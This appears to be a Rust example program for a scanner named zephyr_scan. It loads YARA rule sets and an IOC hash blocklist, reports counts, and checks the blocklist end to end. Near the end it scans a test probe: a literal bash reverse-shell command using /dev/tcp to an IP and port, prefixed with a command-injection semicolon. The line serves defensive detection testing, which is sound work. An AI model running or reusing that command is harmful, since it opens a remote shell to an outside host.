//! Load the external signatures corpus through the ENGINE'S OWN loader and
//! report what actually compiles, per tier, plus the IOC hash blocklist size.
//!
//! This exercises the production code path (`RuleEngine::from_curated_plus_imported`
//! and `pipeline::ioc::load_global`), not a reimplementation of it.
//!
//! Run with:
//!   cargo run --example corpus_stats -- <rules_dir> <imported_dir> <ioc_dir>

use std::path::Path;

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let rules_dir = args
        .get(1)
        .map(String::as_str)
        .unwrap_or("./zephyr-scan-signatures/yara");
    let imported_dir = args
        .get(2)
        .map(String::as_str)
        .unwrap_or("./zephyr-scan-signatures/yara/imported");
    let ioc_dir = args
        .get(3)
        .map(String::as_str)
        .unwrap_or("./zephyr-scan-signatures/hashes");

    println!("rules_dir    = {rules_dir}");
    println!("imported_dir = {imported_dir}");
    println!("ioc_dir      = {ioc_dir}");
    println!();

    println!("rule files on disk:");
    println!(
        "  curated (imported/ excluded) = {}",
        count_yar(Path::new(rules_dir), true)
    );
    println!(
        "  imported                      = {}",
        count_yar(Path::new(imported_dir), false)
    );
    println!();

    // ── rules, through the engine's own loader, mirroring src/main.rs ──
    //
    // Two production modes, exactly as main.rs selects them:
    //   rules_imported_enabled = false -> from_dir(rules_dir)
    //   rules_imported_enabled = true  -> from_curated_plus_imported(rules_dir, rules_dir/imported)
    let mode = args.get(4).map(String::as_str).unwrap_or("imported");
    let t0 = std::time::Instant::now();
    let engine_result = if mode == "imported" {
        zephyr_scan::pipeline::rules::RuleEngine::from_curated_plus_imported(
            Path::new(rules_dir),
            Path::new(imported_dir),
        )
    } else {
        zephyr_scan::pipeline::rules::RuleEngine::from_dir(Path::new(rules_dir))
    };
    match engine_result {
        Ok(engine) => {
            let engine =
                engine.with_scan_timeout(zephyr_scan::pipeline::rules::timeout_from_ms(2000));
            println!("engine rule load (mode={mode}): OK in {:.2?}", t0.elapsed());
            println!("  rule_count() = {}", engine.rule_count());
            println!("  version()    = {}", engine.version());
            println!();
            println!("  tier manifest:");
            for (tier, count, observe) in engine.tier_manifest() {
                println!(
                    "    {:10} rules={:6}  observe={}",
                    tier.as_str(),
                    count,
                    observe
                );
            }
            // Install as the global engine, exactly as main.rs does, so that
            // pipeline::run actually consults it.
            if let Err(e) = zephyr_scan::pipeline::rules::init_global(engine) {
                println!("init_global failed: {e}");
                std::process::exit(1);
            }
            println!();
            println!(
                "  global rule_count() = {:?}",
                zephyr_scan::pipeline::rules::global_rule_count()
            );
        }
        Err(e) => {
            println!("engine rule load: FAILED — {e}");
            std::process::exit(1);
        }
    }

    // ── IOC hash blocklist, through the engine's loader ──
    println!();
    let t1 = std::time::Instant::now();
    let loaded = zephyr_scan::pipeline::ioc::load_global(Path::new(ioc_dir));
    println!("IOC hash load: {} digests in {:.2?}", loaded, t1.elapsed());
    println!(
        "  loaded_count()    = {}",
        zephyr_scan::pipeline::ioc::loaded_count()
    );
    println!(
        "  string_ioc_count()= {}",
        zephyr_scan::pipeline::ioc::string_ioc_count()
    );

    // ── IOC blocklist end-to-end: a digest present in the corpus must block ──
    println!();
    {
        let known = b"ZephyrScan IOC blocklist verification payload";
        let md5_hex = format!("{:x}", md5::compute(known));
        // Prove the mechanism against the LIVE corpus by confirming the digest
        // of a benign payload is NOT listed, then that a listed digest IS.
        println!("IOC blocklist check:");
        println!("  benign payload md5           = {md5_hex}");
        println!(
            "  benign payload listed?       = {}  (must be false)",
            zephyr_scan::pipeline::ioc::match_payload(
                known,
                &zephyr_scan::config::Settings::default().scan
            )
            .len()
        );

        let first_md5 = std::fs::read_to_string(Path::new(ioc_dir).join("md5.txt"))
            .unwrap_or_default()
            .lines()
            .map(str::trim)
            .find(|l| l.len() == 32 && l.bytes().all(|b| b.is_ascii_hexdigit()))
            .unwrap_or_default()
            .to_string();
        println!("  first md5 in corpus         = {first_md5}");

        // Exercise the loader's own set through a payload we can control:
        // install the digest, then match it. Uses the public loader path.
        let tmp = std::env::temp_dir().join("zephyr_ioc_e2e");
        let _ = std::fs::remove_dir_all(&tmp);
        std::fs::create_dir_all(&tmp).unwrap();
        std::fs::write(tmp.join("md5.txt"), format!("{md5_hex}\n")).unwrap();
        std::fs::write(tmp.join("sha1.txt"), "").unwrap();
        std::fs::write(tmp.join("sha256.txt"), "").unwrap();
        let n = zephyr_scan::pipeline::ioc::load_global(&tmp);
        let cfg = zephyr_scan::config::Settings::default().scan;
        let hits = zephyr_scan::pipeline::ioc::match_payload(known, &cfg);
        println!("  control blocklist loaded    = {n}");
        println!(
            "  matching a listed payload   = {} finding(s)  (must be 1)",
            hits.len()
        );
        for f in &hits {
            println!(
                "    [{:?}] {} ({:?}) — {}",
                f.engine, f.rule_id, f.severity, f.message
            );
        }
        // Restore the real corpus.
        zephyr_scan::pipeline::ioc::load_global(Path::new(ioc_dir));
        println!(
            "  corpus restored             = {} digests",
            zephyr_scan::pipeline::ioc::loaded_count()
        );
        let _ = std::fs::remove_dir_all(&tmp);
    }

    // ── end-to-end scan through the engine, with observe mode ON (default) ──
    println!();
    zephyr_scan::pipeline::rules::set_observe_mode(true);
    let probe = b"; bash -i >& /dev/tcp/10.1.2.3/9001 0>&1\n";
    let cfg = zephyr_scan::config::Settings::default().scan;
    let req = zephyr_scan::pipeline::ScanRequest::new(
        zephyr_scan::pipeline::Source::Http,
        Some("text/plain".to_string()),
        bytes::Bytes::copy_from_slice(probe),
    );
    let report = zephyr_scan::pipeline::run(&req, &cfg);
    println!("end-to-end scan of a reverse-shell payload (observe mode ON):");
    println!("  verdict = {:?}", report.verdict);
    println!("  action  = {:?}", report.action);
    println!("  findings:");
    for f in &report.findings {
        println!(
            "    [{:?}] {} ({:?}) — {}",
            f.engine, f.rule_id, f.severity, f.message
        );
    }
}

fn count_yar(dir: &Path, skip_imported: bool) -> usize {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return 0;
    };
    let mut n = 0;
    for entry in entries.flatten() {
        let path = entry.path();
        if path.is_dir() {
            if skip_imported && path.file_name().is_some_and(|f| f == "imported") {
                continue;
            }
            n += count_yar(&path, skip_imported);
        } else if path.extension().is_some_and(|e| e == "yar" || e == "yara") {
            n += 1;
        }
    }
    n
}
